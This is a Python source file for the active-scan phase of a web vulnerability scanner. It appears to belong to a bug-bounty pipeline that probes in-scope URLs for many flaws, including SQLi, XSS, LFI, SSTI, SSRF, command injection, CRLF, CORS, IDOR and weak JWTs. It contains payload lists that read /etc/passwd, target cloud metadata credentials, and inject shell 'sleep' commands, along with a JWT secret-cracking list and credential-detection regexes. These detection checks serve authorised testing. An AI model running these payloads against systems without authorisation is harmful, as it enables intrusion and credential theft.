#!/usr/bin/env python3
"""
Active scan phase. Runs evidence-producing checks against live, in-scope URLs:

  missing_headers · cors · open_redirect · exposed_file · secret_exposure ·
  subdomain_takeover · graphql_introspection · sqli (baseline+time) · xss (reflection) ·
  lfi/path-traversal · ssti (7*7) · ssrf (metadata/file signature) · command_injection (time) ·
  crlf/header-injection · host_header (X-Forwarded-Host) · jwt_weakness (alg=none / weak HMAC)

Each emits a raw Finding (status="raw") with evidence ids; triage.py reproduces them later.
All requests are scope-gated and rate-limited by HttpClient. Detection is non-destructive:
injection checks read a reflected signature or a timing delay — no data-modifying payloads.
"""
import _bootstrap  # noqa: F401
import argparse
import base64
import hashlib
import hmac
import json
import os
import re
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from lib.hunt import Hunt
from lib.findings import Finding, save
from lib.nethttp import HttpClient
from lib.scope import ScopeGuard

MARKER = "bhqz9x7"  # unique reflection marker

SECRET_PATTERNS = {
    "aws_access_key": r"AKIA[0-9A-Z]{16}",
    "google_api_key": r"AIza[0-9A-Za-z\-_]{35}",
    "slack_token": r"xox[baprs]-[0-9A-Za-z\-]{10,48}",
    "private_key": r"-----BEGIN (?:RSA|EC|DSA|OPENSSH|PRIVATE) PRIVATE KEY-----",
    "stripe_key": r"sk_live_[0-9a-zA-Z]{24,}",
    "github_token": r"gh[pousr]_[0-9A-Za-z]{36,}",
    "generic_secret": r"(?i)(?:api[_-]?key|secret|passwd|password|token)['\"]?\s*[:=]\s*['\"][0-9a-zA-Z\-_]{16,}['\"]",
    "jwt": r"eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}",
}

TAKEOVER_SIGS = {
    "GitHub Pages": "There isn't a GitHub Pages site here",
    "AWS S3": "NoSuchBucket",
    "Heroku": "No such app",
    "Shopify": "Sorry, this shop is currently unavailable",
    "Fastly": "Fastly error: unknown domain",
    "Pantheon": "The gods are wise, but do not know of the site",
    "Tumblr": "Whatever you were looking for doesn't currently exist",
    "Surge.sh": "project not found",
    "Bitbucket": "Repository not found",
}

REDIRECT_PARAMS = ["next", "url", "redirect", "return", "returnTo", "dest", "destination",
                   "continue", "redirect_uri", "callback", "u"]
SQLI_PARAMS_HINT = ["id", "user", "q", "search", "page", "cat", "category", "product", "item"]

# --- LFI / path traversal -------------------------------------------------
LFI_PAYLOADS = [
    "../../../../../../../../etc/passwd",
    "....//....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "/etc/passwd",
    "..\\..\\..\\..\\..\\..\\windows\\win.ini",
]
LFI_SIGS = [re.compile(r"root:.*:0:0:"), re.compile(r"\[(?:fonts|extensions|mci extensions)\]", re.I),
            re.compile(r"daemon:.*:/usr/sbin")]

# --- SSTI ------------------------------------------------------------------
SSTI_MARK = "bhss"
SSTI_PAYLOADS = [f"{SSTI_MARK}{{{{7*7}}}}", f"{SSTI_MARK}${{7*7}}",
                 f"{SSTI_MARK}<%= 7*7 %>", f"{SSTI_MARK}#{{7*7}}", f"{SSTI_MARK}{{7*7}}"]
SSTI_HIT = f"{SSTI_MARK}49"

# --- SSRF (signature-confirmed only; blind SSRF needs an OOB collaborator) --
SSRF_PARAMS = ["url", "uri", "u", "link", "src", "source", "dest", "destination", "redirect",
               "redirect_uri", "callback", "webhook", "target", "feed", "host", "site",
               "domain", "path", "file", "document", "view", "page", "image", "img", "proxy",
               "fetch", "load", "to", "out", "next", "data", "reference"]
SSRF_TARGETS = ["http://169.254.169.254/latest/meta-data/", "http://[::ffff:169.254.169.254]/latest/meta-data/",
                "http://127.0.0.1/", "file:///etc/passwd"]
SSRF_SIGS = ["ami-id", "iam/security-credentials", "instance-id", "ami-launch-index",
             "root:x:0:0", "computeMetadata", "placement/availability-zone"]

# --- command injection (time-based, double-confirmed) ----------------------
CMDI_PAYLOADS = [";sleep 5", "|sleep 5", "$(sleep 5)", "`sleep 5`", "&&sleep 5", "%0asleep 5"]

# --- CRLF / header injection ----------------------------------------------
CRLF_HEADER = "bhqz-crlf"
CRLF_PAYLOADS = [f"%0d%0a{CRLF_HEADER}:injected", f"%0a{CRLF_HEADER}:injected",
                 f"\r\n{CRLF_HEADER}:injected"]

# --- host-header injection -------------------------------------------------
EVIL_HOST = "evil-bhqz.example"

# --- JWT secret crack list (tiny; flags trivially-keyed HS256 tokens) ------
JWT_WEAK_SECRETS = ["secret", "password", "123456", "admin", "jwt", "key", "changeme",
                    "secret123", "your-256-bit-secret", "supersecret", "test", "private",
                    "qwerty", "0000", "s3cr3t"]


SENSITIVE_PATH = re.compile(
    r"/(admin|account|dashboard|api|internal|user|users|me|profile|settings|billing|"
    r"invoice|order|orders|config|manage|console|private|report|export)(/|$|\?|\.)", re.I)
ID_PARAM_NAMES = {"id", "user_id", "uid", "account", "account_id", "order_id", "invoice",
                  "doc", "document", "file", "user", "customer", "customer_id", "object",
                  "record", "pid", "oid", "uuid", "ref", "no", "num"}
ERR_MARKERS = ("not found", "forbidden", "access denied", "unauthorized", "404", "error",
               "login", "sign in", "permission")


class Scanner:
    def __init__(self, hunt, guard):
        self.hunt = hunt
        self.guard = guard
        self.has_auth = bool(guard.auth)
        self.client = HttpClient(guard, evidence_dir=hunt.evidence_dir)
        self.findings = []
        self._lock = threading.Lock()

    def emit(self, **kw):
        f = Finding(**kw)
        with self._lock:   # thread-safe: scanners run concurrently across hosts/URLs
            save(f, self.hunt.dir)
            self.findings.append(f)
            print(f"    [{f.severity.upper()}] {f.type}: {f.url} (conf {f.confidence})")
            self.hunt.log("finding", type=f.type, severity=f.severity, url=f.url)
        return f

    # ---- checks ---------------------------------------------------------
    def check_headers(self, url, host):
        r = self.client.get(url)
        if r.status is None:
            return
        wanted = {
            "content-security-policy": "missing CSP (XSS/clickjacking mitigation)",
            "strict-transport-security": "missing HSTS (TLS downgrade)",
            "x-frame-options": "missing X-Frame-Options (clickjacking)",
            "x-content-type-options": "missing X-Content-Type-Options (MIME sniffing)",
        }
        missing = [desc for h, desc in wanted.items() if not r.header(h)]
        if missing:
            self.emit(type="missing_headers", target=host, url=url, severity="low",
                      title=f"Missing security headers on {host}",
                      description="; ".join(missing), confidence=95,
                      impact="Weakens defense-in-depth against XSS/clickjacking/MITM.",
                      evidence_ids=[r.evidence_id], repro=f"curl -skI {url}")

    def check_cors(self, url, host):
        evil = "https://evil-bhqz.example"
        r = self.client.get(url, headers={"Origin": evil})
        acao = r.header("Access-Control-Allow-Origin")
        acac = r.header("Access-Control-Allow-Credentials")
        if acao == evil and acac.lower() == "true":
            self.emit(type="cors", target=host, url=url, severity="high",
                      title=f"CORS reflects arbitrary origin with credentials on {host}",
                      description=f"ACAO reflected attacker origin ({evil}) with ACAC=true.",
                      impact="Cross-origin theft of authenticated responses (account data).",
                      confidence=85, evidence_ids=[r.evidence_id],
                      repro=f"curl -sk -H 'Origin: {evil}' {url}  # observe ACAO + ACAC")
        elif acao == "*" and acac.lower() == "true":
            self.emit(type="cors", target=host, url=url, severity="medium",
                      title=f"CORS wildcard with credentials on {host}",
                      description="ACAO=* together with ACAC=true is invalid and risky.",
                      confidence=70, evidence_ids=[r.evidence_id])

    def check_open_redirect(self, url, host):
        s = urlsplit(url)
        evil = "https://evil-bhqz.example/"
        for param in REDIRECT_PARAMS:
            q = dict(parse_qsl(s.query))
            q[param] = evil
            test = urlunsplit((s.scheme, s.netloc, s.path, urlencode(q), ""))
            r = self.client.get(test, allow_redirects=False)
            loc = r.header("Location")
            if r.status in (301, 302, 303, 307, 308) and loc.startswith(evil.rstrip("/")):
                self.emit(type="open_redirect", target=host, url=test, param=param,
                          severity="medium",
                          title=f"Open redirect via '{param}' on {host}",
                          description=f"Redirects to attacker-controlled {loc}",
                          impact="Phishing, OAuth token theft via redirect_uri abuse.",
                          confidence=85, evidence_ids=[r.evidence_id], repro=f"curl -skI '{test}'")
                return

    def check_exposed_files(self, base, host):
        # Catch-all detection: a server that 200s a random path makes file probes meaningless.
        rand = self.client.get(base.rstrip("/") + "/bhqz-nonexistent-9z7x")
        catchall = rand.status == 200
        catchall_body = rand.body if catchall else None

        probes = {
            "/.git/config": "[core]",
            "/.env": "=",
            "/.DS_Store": "Bud1",
            "/config.php.bak": "<?php",
            "/server-status": "Apache Server Status",
            "/actuator/env": "propertySources",
            "/phpinfo.php": "phpinfo()",
        }
        for path, sig in probes.items():
            r = self.client.get(base.rstrip("/") + path)
            if r.status != 200 or sig not in r.body or len(r.body) <= 5:
                continue
            if catchall and r.body == catchall_body:
                continue  # server returns same page for everything — not a real exposure
            sev = "high" if path in ("/.git/config", "/.env", "/config.php.bak", "/actuator/env") else "medium"
            self.emit(type="exposed_file", target=host, url=base.rstrip("/") + path,
                      severity=sev, title=f"Exposed sensitive file {path} on {host}",
                      description=f"{path} is publicly readable (signature matched).",
                      impact="May leak source, credentials, or config.",
                      confidence=80, evidence_ids=[r.evidence_id])

    def check_secrets(self, url, host):
        r = self.client.get(url)
        if r.status is None:
            return
        # scan the page + its same-origin JS bundles
        bodies = [(url, r.body)]
        for js in re.findall(r'src=["\']([^"\']+\.js[^"\']*)["\']', r.body)[:8]:
            ju = js if js.startswith("http") else urlsplit(url)._replace(path=js, query="").geturl() if js.startswith("/") else None
            if ju:
                jr = self.client.get(ju)
                if jr.status == 200:
                    bodies.append((ju, jr.body))
        for src, body in bodies:
            for name, pat in SECRET_PATTERNS.items():
                m = re.search(pat, body)
                if m:
                    snip = m.group(0)[:40]
                    sev = "high" if name in ("aws_access_key", "private_key", "stripe_key", "github_token") else "medium"
                    self.emit(type="secret_exposure", target=host, url=src, severity=sev,
                              title=f"Possible {name} exposed in {host}",
                              description=f"Pattern '{name}' matched: {snip}...",
                              impact="Leaked credential may grant access to backend services.",
                              confidence=60, evidence_ids=[r.evidence_id],
                              repro=f"grep -E '{pat[:30]}' <(curl -sk '{src}')")
                    break

    def check_takeover(self, url, host):
        r = self.client.get(url)
        for provider, sig in TAKEOVER_SIGS.items():
            if sig.lower() in r.body.lower():
                self.emit(type="subdomain_takeover", target=host, url=url, severity="high",
                          title=f"Possible subdomain takeover ({provider}) on {host}",
                          description=f"Dangling-resource fingerprint for {provider} matched.",
                          impact="Attacker may claim the resource and serve content on your domain.",
                          confidence=70, evidence_ids=[r.evidence_id])
                return

    def check_graphql(self, base, host):
        q = '{"query":"{__schema{queryType{name}}}"}'
        for path in ("/graphql", "/api/graphql", "/v1/graphql", "/query"):
            r = self.client.post(base.rstrip("/") + path, data=q,
                                 headers={"Content-Type": "application/json"})
            if r.status == 200 and "__schema" in r.body and "queryType" in r.body:
                self.emit(type="graphql_introspection", target=host,
                          url=base.rstrip("/") + path, severity="medium",
                          title=f"GraphQL introspection enabled on {host}",
                          description="Full schema disclosed via introspection.",
                          impact="Exposes all types/queries/mutations, aiding further attacks.",
                          confidence=90, evidence_ids=[r.evidence_id])
                return

    def check_sqli(self, url, host):
        s = urlsplit(url)
        params = dict(parse_qsl(s.query))
        if not params:
            return
        for param in list(params)[:6]:
            base = self.client.get(url)
            base_t = base.elapsed
            # error-based signal
            err_url = self._with(s, params, param, params[param] + "'")
            er = self.client.get(err_url)
            sql_errors = ["sql syntax", "mysql_fetch", "ora-01756", "psql:",
                          "sqlite_", "unclosed quotation", "odbc", "syntax error at or near"]
            if any(e in er.body.lower() for e in sql_errors):
                self.emit(type="sqli", target=host, url=err_url, param=param, severity="high",
                          title=f"SQL error triggered via '{param}' on {host}",
                          description="Single-quote injection produced a database error message.",
                          impact="Likely SQL injection — data exfiltration / auth bypass.",
                          confidence=75, evidence_ids=[er.evidence_id], repro=f"curl -sk '{err_url}'")
                return
            # time-based signal (confirm twice to cut false positives)
            payload = "1) AND SLEEP(5)-- -" if params[param].isdigit() else "' AND SLEEP(5)-- -"
            t_url = self._with(s, params, param, params[param] + payload)
            d1 = self.client.get(t_url).elapsed
            if d1 >= 4.5 and base_t < 2:
                d2 = self.client.get(t_url).elapsed
                if d2 >= 4.5:
                    self.emit(type="sqli", target=host, url=t_url, param=param, severity="high",
                              title=f"Time-based blind SQLi via '{param}' on {host}",
                              description=f"SLEEP(5) payload delayed response ~{d1:.1f}s vs baseline {base_t:.1f}s (confirmed x2).",
                              impact="Blind SQL injection — full DB read possible.",
                              confidence=80, evidence_ids=[base.evidence_id], repro=f"curl -sk '{t_url}'")
                    return

    def check_xss(self, url, host):
        s = urlsplit(url)
        params = dict(parse_qsl(s.query))
        if not params:
            return
        probe = f"<{MARKER}>"
        for param in list(params)[:6]:
            t_url = self._with(s, params, param, probe)
            r = self.client.get(t_url)
            if probe in r.body and "text/html" in r.header("Content-Type", "").lower():
                self.emit(type="xss", target=host, url=t_url, param=param, severity="medium",
                          title=f"Reflected unencoded input via '{param}' on {host}",
                          description=f"Marker {probe} reflected unencoded in HTML response (potential XSS).",
                          impact="Reflected XSS — session theft, action on behalf of user.",
                          confidence=55, evidence_ids=[r.evidence_id],
                          repro=f"curl -sk '{t_url}'  # observe {probe} unescaped")
                return

    def check_lfi(self, url, host):
        s = urlsplit(url)
        params = dict(parse_qsl(s.query))
        if not params:
            return
        for param in list(params)[:6]:
            for payload in LFI_PAYLOADS:
                t_url = self._with(s, params, param, payload)
                r = self.client.get(t_url)
                if r.status is None:
                    continue
                if any(sig.search(r.body) for sig in LFI_SIGS):
                    self.emit(type="lfi", target=host, url=t_url, param=param, severity="high",
                              title=f"Local file inclusion / path traversal via '{param}' on {host}",
                              description=f"Payload {payload!r} returned a system file (passwd/win.ini signature).",
                              impact="Arbitrary file read — source, config, credentials disclosure.",
                              confidence=80, evidence_ids=[r.evidence_id], repro=f"curl -sk '{t_url}'")
                    return

    def check_ssti(self, url, host):
        s = urlsplit(url)
        params = dict(parse_qsl(s.query))
        if not params:
            return
        for param in list(params)[:6]:
            for payload in SSTI_PAYLOADS:
                t_url = self._with(s, params, param, payload)
                r = self.client.get(t_url)
                if r.status is None:
                    continue
                # Eval happened only if the arithmetic was computed (bhss49), not echoed literally.
                if SSTI_HIT in r.body and payload not in r.body:
                    self.emit(type="ssti", target=host, url=t_url, param=param, severity="high",
                              title=f"Server-side template injection via '{param}' on {host}",
                              description=f"Payload {payload!r} evaluated to '{SSTI_HIT}' (7*7=49) in the response.",
                              impact="Template injection — frequently escalates to RCE.",
                              confidence=75, evidence_ids=[r.evidence_id], repro=f"curl -sk '{t_url}'")
                    return

    def check_ssrf(self, url, host):
        s = urlsplit(url)
        params = dict(parse_qsl(s.query))
        if not params:
            return
        candidates = [p for p in params if p.lower() in SSRF_PARAMS]
        for param in candidates[:4]:
            for target in SSRF_TARGETS:
                t_url = self._with(s, params, param, target)
                r = self.client.get(t_url, headers={"Metadata-Flavor": "Google"})
                if r.status is None:
                    continue
                if any(sig in r.body for sig in SSRF_SIGS):
                    self.emit(type="ssrf", target=host, url=t_url, param=param, severity="critical",
                              title=f"Server-side request forgery via '{param}' on {host}",
                              description=f"Param fetched {target} and the response leaked internal "
                                          "metadata/file content.",
                              impact="SSRF to cloud metadata / internal services — credential theft, pivot.",
                              confidence=80, evidence_ids=[r.evidence_id], repro=f"curl -sk '{t_url}'")
                    return

    def check_cmdi(self, url, host):
        s = urlsplit(url)
        params = dict(parse_qsl(s.query))
        if not params:
            return
        for param in list(params)[:6]:
            base_t = self.client.get(url).elapsed
            if base_t >= 2:
                continue
            for payload in CMDI_PAYLOADS:
                t_url = self._with(s, params, param, params[param] + payload)
                d1 = self.client.get(t_url).elapsed
                if d1 >= 4.5:
                    d2 = self.client.get(t_url).elapsed   # confirm twice (cuts jitter FPs)
                    if d2 >= 4.5:
                        self.emit(type="command_injection", target=host, url=t_url, param=param,
                                  severity="critical",
                                  title=f"OS command injection via '{param}' on {host}",
                                  description=f"Payload {payload!r} delayed the response ~{d1:.1f}s "
                                              f"(baseline {base_t:.1f}s), confirmed x2.",
                                  impact="Arbitrary command execution on the server.",
                                  confidence=80, evidence_ids=[], repro=f"curl -sk '{t_url}'")
                        return

    def check_crlf(self, url, host):
        s = urlsplit(url)
        params = dict(parse_qsl(s.query))
        if not params:
            return
        for param in list(params)[:6]:
            for payload in CRLF_PAYLOADS:
                t_url = self._with(s, params, param, payload)
                r = self.client.get(t_url, allow_redirects=False)
                if r.status is not None and r.header(CRLF_HEADER):
                    self.emit(type="crlf", target=host, url=t_url, param=param, severity="medium",
                              title=f"CRLF / response header injection via '{param}' on {host}",
                              description=f"Injected '{CRLF_HEADER}' header appeared in the response.",
                              impact="Header injection — response splitting, cache poisoning, cookie setting.",
                              confidence=80, evidence_ids=[r.evidence_id], repro=f"curl -ski '{t_url}'")
                    return

    def check_host_header(self, url, host):
        # X-Forwarded-Host poisoning is the common, low-risk-to-test variant (password-reset poisoning).
        r = self.client.get(url, headers={"X-Forwarded-Host": EVIL_HOST,
                                          "X-Forwarded-Scheme": "https"}, allow_redirects=False)
        if r.status is None:
            return
        loc = r.header("Location")
        reflected_in_link = EVIL_HOST in loc or re.search(
            r'(?:href|action|src)=["\']https?://' + re.escape(EVIL_HOST), r.body)
        if reflected_in_link:
            self.emit(type="host_header", target=host, url=url, severity="medium",
                      title=f"Host header injection (X-Forwarded-Host reflected) on {host}",
                      description=f"X-Forwarded-Host: {EVIL_HOST} was reflected into a Location/link.",
                      impact="Password-reset poisoning, cache poisoning, open-redirect-style abuse.",
                      confidence=70, evidence_ids=[r.evidence_id],
                      repro=f"curl -ski -H 'X-Forwarded-Host: {EVIL_HOST}' '{url}'")

    def check_jwt(self, url, host):
        r = self.client.get(url)
        if r.status is None:
            return
        blob = r.body + " " + " ".join(r.headers.get(h, "") for h in r.headers)
        for tok in set(re.findall(r"eyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}", blob)):
            hdr = _jwt_segment(tok.split(".")[0])
            if not hdr:
                continue
            alg = str(hdr.get("alg", "")).lower()
            if alg == "none":
                self.emit(type="jwt_weakness", target=host, url=url, severity="high",
                          title=f"JWT accepts alg=none on {host}",
                          description="A token using the 'none' algorithm was observed — signature not enforced.",
                          impact="Token forgery / authentication bypass.",
                          confidence=70, evidence_ids=[r.evidence_id], repro=f"echo '{tok}' | cut -d. -f1 | base64 -d")
                return
            if alg.startswith("hs"):
                cracked = _crack_hs(tok, alg)
                if cracked:
                    self.emit(type="jwt_weakness", target=host, url=url, severity="high",
                              title=f"JWT signed with weak/guessable HMAC secret on {host}",
                              description=f"The {alg.upper()} signature verified against the trivial secret '{cracked}'.",
                              impact="Attacker can forge arbitrary tokens — full authentication bypass / privilege escalation.",
                              confidence=85, evidence_ids=[r.evidence_id],
                              repro=f"Verify HS256 of the JWT with secret '{cracked}'")
                    return

    # ---- authenticated checks (only meaningful with a configured session) ----
    def check_access_control(self, url, host):
        """Broken access control: a session-protected-looking resource served WITHOUT the session."""
        if not self.has_auth:
            return
        s = urlsplit(url)
        if not SENSITIVE_PATH.search(s.path + "?" + s.query):
            return
        authed = self.client.get(url, authenticated=True)
        if authed.status != 200 or len(authed.body) < 80:
            return
        unauth = self.client.get(url, authenticated=False)
        if unauth.status == 200 and _similar(authed.body, unauth.body) and not _looks_like_login(unauth.body):
            self.emit(type="access_control", target=host, url=url, severity="high",
                      title=f"Broken access control: protected resource reachable unauthenticated on {host}",
                      description="A sensitive endpoint returned equivalent content with and without the "
                                  "authorized session — authentication/authorization is not enforced.",
                      impact="Unauthenticated access to protected data/functionality.",
                      confidence=55, evidence_ids=[authed.evidence_id, unauth.evidence_id],
                      repro=f"curl -sk '{url}'   # no cookie/token, still 200 with the same content")

    def check_idor(self, url, host):
        """BOLA/IDOR candidate: with the session, tampering an object id still returns another object."""
        if not self.has_auth:
            return
        s = urlsplit(url)
        params = dict(parse_qsl(s.query))
        if not params:
            return
        for param, val in params.items():
            if not (param.lower() in ID_PARAM_NAMES or (val.isdigit() and len(val) <= 9)):
                continue
            base = self.client.get(url)
            if base.status != 200 or len(base.body) < 30 or _err_page(base.body):
                continue
            tampered = str(int(val) - 1) if (val.isdigit() and int(val) > 1) else val + "1"
            t_url = self._with(s, params, param, tampered)
            r = self.client.get(t_url)
            if (r.status == 200 and len(r.body) > 30 and not _err_page(r.body)
                    and r.body != base.body and _similar(base.body, r.body)):
                self.emit(type="idor", target=host, url=t_url, param=param, severity="high",
                          title=f"Possible IDOR/BOLA via '{param}' on {host}",
                          description=f"Changing '{param}' from {val!r} to {tampered!r} returned a different "
                                      "object (HTTP 200, similar structure) under the same session.",
                          impact="Horizontal/vertical access to other users' objects (BOLA).",
                          confidence=45, evidence_ids=[base.evidence_id, r.evidence_id],
                          validation_note="Heuristic lead — manually confirm the second object belongs to "
                                          "another user before reporting.",
                          repro=f"curl -sk '{t_url}'  # vs baseline {param}={val}")
                return

    def _with(self, s, params, param, value):
        q = dict(params)
        q[param] = value
        return urlunsplit((s.scheme, s.netloc, s.path, urlencode(q, safe="()'- "), ""))


def _err_page(body):
    low = body[:2000].lower()
    return any(m in low for m in ERR_MARKERS)


def _looks_like_login(body):
    low = body[:4000].lower()
    return ("type=\"password\"" in low or "type='password'" in low
            or "sign in" in low or "log in" in low or "login" in low)


def _similar(a, b):
    """Rough structural similarity by length ratio — same template, different/!data."""
    la, lb = len(a), len(b)
    if la == 0 or lb == 0:
        return False
    return 0.7 <= (min(la, lb) / max(la, lb)) <= 1.0


def _b64url_decode(seg):
    seg += "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg)


def _jwt_segment(seg):
    try:
        return json.loads(_b64url_decode(seg))
    except Exception:
        return None


def _crack_hs(tok, alg):
    """Return the secret if the HMAC signature matches a trivially weak key, else None."""
    try:
        header_b64, payload_b64, sig_b64 = tok.split(".")
    except ValueError:
        return None
    digest = {"hs256": hashlib.sha256, "hs384": hashlib.sha384, "hs512": hashlib.sha512}.get(alg)
    if not digest:
        return None
    signing_input = f"{header_b64}.{payload_b64}".encode()
    try:
        want = _b64url_decode(sig_b64)
    except Exception:
        return None
    for secret in JWT_WEAK_SECRETS:
        if hmac.compare_digest(hmac.new(secret.encode(), signing_input, digest).digest(), want):
            return secret
    return None


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--hunt-dir", required=True)
    p.add_argument("--max-urls", type=int, default=120,
                   help="Cap parametered URLs tested for injection.")
    p.add_argument("--workers", type=int, default=6,
                   help="Concurrent workers (rate limit is still enforced globally).")
    args = p.parse_args()

    hunt = Hunt(args.hunt_dir)
    guard = ScopeGuard.from_hunt(args.hunt_dir)
    with open(os.path.join(args.hunt_dir, "recon.json")) as f:
        recon = json.load(f)

    sc = Scanner(hunt, guard)
    from lib.scope import normalize_host

    HOST_CHECKS = (sc.check_headers, sc.check_cors, sc.check_secrets, sc.check_takeover,
                   sc.check_exposed_files, sc.check_graphql, sc.check_host_header, sc.check_jwt)
    URL_CHECKS = (sc.check_open_redirect, sc.check_sqli, sc.check_xss, sc.check_lfi,
                  sc.check_ssti, sc.check_ssrf, sc.check_cmdi, sc.check_crlf,
                  sc.check_access_control, sc.check_idor)
    if sc.has_auth:
        print("[*] Authenticated session present — access-control & IDOR checks enabled.")

    def run_checks(checks, url):
        host = normalize_host(url)
        if not guard.is_in_scope(host):
            return
        for fn in checks:
            try: fn(url, host)
            except Exception as e: print(f"    [!] {fn.__name__} @ {url}: {e}")

    def parallel(label, checks, urls):
        urls = list(urls)
        if not urls:
            return
        print(f"[*] {label}: {len(urls)} targets x {len(checks)} checks ({args.workers} workers)")
        with ThreadPoolExecutor(max_workers=max(1, args.workers)) as ex:
            list(ex.map(lambda u: run_checks(checks, u), urls))

    # per-live-host checks
    parallel("Host checks", HOST_CHECKS, [l["url"] for l in recon.get("live", [])])

    # per-URL (with params) injection checks
    param_urls = [u for u in recon.get("urls", []) if "?" in u and "=" in u][: args.max_urls]
    parallel("Injection checks", URL_CHECKS, param_urls)

    # access-control sweep over param-less sensitive endpoints (only with a session)
    if sc.has_auth:
        ac_urls = [u for u in recon.get("urls", [])[: args.max_urls * 3] if "?" not in u]
        parallel("Access-control sweep", (sc.check_access_control,), ac_urls)

    hunt.stat("raw_findings", len(sc.findings))
    hunt.set_phase("cve")
    print(f"[+] Scan complete: {len(sc.findings)} raw findings.")


if __name__ == "__main__":
    main()
